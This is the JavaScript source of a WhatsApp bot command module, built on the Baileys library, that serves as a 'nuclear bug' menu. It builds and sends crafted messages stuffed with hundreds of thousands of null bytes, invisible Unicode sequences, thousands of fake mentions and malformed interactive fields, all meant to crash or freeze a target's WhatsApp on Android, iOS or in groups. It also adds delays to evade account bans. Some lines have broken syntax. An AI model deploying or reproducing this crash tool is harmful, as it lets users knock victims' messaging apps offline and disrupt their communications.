const crypto = require('crypto');
const {
    generateWAMessage,
    generateWAMessageFromContent,
    proto
} = require('@whiskeysockets/baileys');

function digits(v) { return String(v || "").split(":")[0].replace(/\D/g, ""); }
function normList(list) { if (!Array.isArray(list)) return []; return list.map(x => digits(x)); }

function getAllParticipantIds(p) {
  const ids = new Set();
  const add = (v) => { const d = digits(v); if (d) ids.add(d); };
  add(p.id); add(p.lid); add(p.phoneNumber); add(p.jid); add(p.pn);
  if (p.id) add(String(p.id).split(":")[0].split("@")[0]);
  if (p.lid) add(String(p.lid).split(":")[0].split("@")[0]);
  return ids;
}

function getAllSenderIds(m, sender) {
  const ids = new Set();
  const add = (v) => { const d = digits(v); if (d) ids.add(d); };
  add(sender); add(m?.sender); add(m?.key?.participant); add(m?.key?.participantAlt); add(m?.key?.remoteJidAlt);
  return ids;
}

function isPairedOwner(sock, ids) {
  if (!sock?.user) return false;
  return ids.has(digits(sock.user.id)) || (digits(sock.user.lid) && ids.has(digits(sock.user.lid)));
}

function isMainOwner(ids, config) {
  const list = [...(config?.mainOwner  []), process.env.MAIN_OWNER  "", process.env.OWNER_NUMBER || ""].map(digits).filter(Boolean);
  for (const id of ids) if (list.includes(id)) return true;
  return false;
}

function isAnyOwner(sock, m, sender, config) {
  if (m?.key?.fromMe || m?.fromMe) return true;
  if (m?.isOwner) return true;
  const ids = getAllSenderIds(m, sender);
  return isPairedOwner(sock, ids) || isMainOwner(ids, config);
}

async function antibanDelay(sock, from, m, delayMs = 2000) {
  await new Promise(r => setTimeout(r, delayMs));
}

// ==========================================
// FACELESS NUCLEAR RELAY ENGINE - NO MERCY
// ==========================================
async function sendNuclearPayload(sock, target, type) {
    const nullBomb = "\u0000".repeat(500000); // 500k Null Bytes for instant crash
    const voidSeq = "\u2061\u2062\u2063\u2064\u2065\u2066\u2067\u2068\u2069".repeat(1000);

    const MentionBang = [
        "0@s.whatsapp.net",
        ...Array.from({ length: 2000 }, () => Math.floor(Math.random() * 999999999) + "@s.whatsapp.net")
    ];

    let rawContent;

    switch (type) {
        case "DELAY-DX":
        case "DELAY-PURE":
        case "DELAY-INVIS":
            rawContent = {
                groupStatusMessageV2: {
                    message: {
                        viewOnceMessage: {
                            message: {
                                interactiveMessage: {
                                    header: { title: "VOID" + nullBomb, hasMediaAttachment: false },
                                    body: { text: "VOID" + nullBomb },
                                    footer: { text: "VOID" + nullBomb },
                                    nativeFlowMessage: { buttons: [], messageParamsJson: "x" }
                                }
                            }
                        }
                    }
                }
            };
            break;

        case "CRASH-WA":
        case "CRASH-MSG":
        case "CRASH-HOME":
        case "ANDRO-BUG":
            rawContent = {
                groupStatusMessageV2: {
                    message: {
                        extendedTextMessage: {
                            text: nullBomb,
                            contextInfo: { participant: target, MentionBang }
                        },
                        nativeFlowResponseMessage: {
                            name: nullBomb,
                            paramsJson: JSON.stringify({ id: "꧀" + "ြ" + "𑇂𑆵𑆴𑆿" })
                        }
                    }
                }
            };
            break;

        case "CRASH-CALL":
        case "CRASH-VIS":
        case "CRASH-INT":
        case "IOS-BUG":
            rawContent = {
                groupStatusMessageV2: {
                    message: {
                        viewOnceMessage: {
                            message: {
                                interactiveMessage: {
                                    header: { title: voidSeq + nullBomb, hasMediaAttachment: true },
                                    body: { text: voidSeq + nullBomb },
                                    footer: { text: voidSeq + nullBomb },
                                    nativeFlowMessage: { buttons: [], messageParamsJson: "{" }
                                }
                            }
                        }
                    }
                }
            };
            break;

        case "GROUP-BUG":
        default:
            rawContent = {
                groupStatusMessageV2: {
                    message: {
                        extendedTextMessage: { text: nullBomb + voidSeq },
                        nativeFlowResponseMessage: { name: nullBomb, paramsJson: "{\"crash\":true}" }
                    }
                }
            };
    }

    await sock.relayMessage(target, rawContent, { isSecret: true });
}

module.exports = {
  name: "bug-menu",
  aliases: ["bug", "androidbug", "iosbug", "groupbug", "delay-dx", "crash-wa", "crash-msg", "delay-hard", "delay-btn", "delay-pure", "delay-invis", "delay-andro", "crash-vis", "crash-int", "crash-call", "crash-home", "ios-bug", "andro-bug", "group-bug"],
  desc: "Faceless Nuclear Bug Suite - Owner Only",
  category: "Bug",
  ownerOnly: true, // Strictly locked to Bot Owner
  execute: async (a, b, c) => {
    let sock, m, args, from, sender, isOwner, config, reply;
    if (a && a.sock) { ({ sock, m, args = [], from, sender, isOwner, config, reply } = a); }
    else { sock = a; m = b; const ctx = c  {}; args = ctx.args  []; from = ctx.from  m?.chat  m?.from; sender = ctx.sender  m?.sender; isOwner = ctx.isOwner  m?.isOwner; config = ctx.config; reply = ctx.reply || m?.reply; }
    if (!reply) reply = async (txt) => await sock.sendMessage(from, { text: txt }, { quoted: m });
    if (!config) config = { mainOwner: [] };

    // OWNER ONLY CHECK (Double security)
    if (!isAnyOwner(sock, m, sender, config)) return reply("⛔ This nuclear arsenal is reserved for the Bot Owner only.");

    const cmd = (m?.text || "").split(" ")[0].toUpperCase().replace(".", "");
    const chat = from;

    const bugMap = {
      "DELAY-DX": "DELAY-DX", "CRASH-WA": "CRASH-WA", "CRASH-MSG": "CRASH-MSG", "DELAY-HARD": "DELAY-DX",
      "DELAY-BTN": "DELAY-PURE", "DELAY-PURE": "DELAY-PURE", "DELAY-INVIS": "DELAY-INVIS", "DELAY-ANDRO": "DELAY-DX",
      "CRASH-VIS": "CRASH-VIS", "CRASH-INT": "CRASH-INT", "CRASH-CALL": "CRASH-CALL", "CRASH-HOME": "CRASH-HOME",
      "IOS-BUG": "IOS-BUG", "ANDRO-BUG": "ANDRO-BUG", "GROUP-BUG": "GROUP-BUG"
    };

    const bugType = bugMap[cmd] || (args[0] ? bugMap[args[0].toUpperCase()] : null);

    if (!bugType) {
      return reply("> ╭┈〔 𝙰𝙽𝙳𝚁𝙾 𝙱𝚄𝙶 〕\n> ┆𖤍╭────↯\n> ┃𖤍│ ᖫ 𝚅𝙸𝚂𝙱𝙻𝙴 𝙱𝚄𝙶 ᖭ\n> ┃𖤍│ ╰━➤ 𝙳𝙴𝙻𝙰𝚈 𝚇 𝙲𝚁𝙰𝚂𝙷\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙳𝚇\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝚆𝙰\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙼𝚂𝙶\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙷𝙰𝚁𝙳\n> ┃𖤍│\n> ┃𖤍│ ᖫ 𝙸𝙽𝚅𝙸𝚂𝙱𝙻𝙴 𝙱𝚄𝙶 ᖭ\n> ┃𖤍│ ╰━➤ 𝙳𝙴𝙻𝙰𝚈 𝙸𝙽𝚅𝙸𝚂\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙱𝚃𝙽\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙿𝚄𝚁𝙴\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙸𝙽𝚅𝙸𝚂\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙰𝙽𝙳𝚁𝙾\n> ┃𖤍│\n> ┃𖤍│ ᖫ 𝚅𝙸𝚂𝙱𝙻𝙴 𝙱𝚄𝙶 ᖭ\n> ┃𖤍│ ╰━➤ 𝙲𝚁𝙰𝚂𝙷 𝙷𝙾𝙼𝙴\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝚅𝙸𝚂\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙸𝙽𝚃\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙲𝙰𝙻𝙻\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙷𝙾𝙼𝙴\n> ┆𖤍╰────↯\n> ╰┄┄┄┄┄┄┄┄┄┄┄┄┄〩\n\n> ╭┈〔 𝙱𝚄𝙶 𝙼𝙴𝙽𝚄 〕\n> ┆𖤍╭────↯\n> ┃𖤍│ → 𝙱𝚄𝙶 𝙵𝙴𝙰𝚃𝚄𝚁𝙴\n> ┃𖤍│➣ .𝙸𝙾𝚂-𝙱𝚄𝙶\n> ┃𖤍│➣ .𝙰𝙽𝙳𝚁𝙾-𝙱𝚄𝙶\n> ┃𖤍│➣ .𝙶𝚁𝙾𝚄𝙿-𝙱𝚄𝙶\n> ┆𖤍╰────↯\n> ╰┄┄┄┄┄┄┄┄┄┄┄┄┄〩");
    }

    // Antiban delay to protect the Bot Owner's account
    await antibanDelay(sock, from, m, 2500);
    try {
        await sendNuclearPayload(sock, chat, bugType);
        return reply(✅ ${bugType} Deployed by Faceless.\n💀 Target: Force Quit initiated.);
    } catch (e) {
        return reply(⚠️ Nuclear failure: ${e.message});
    }
  }
};
`
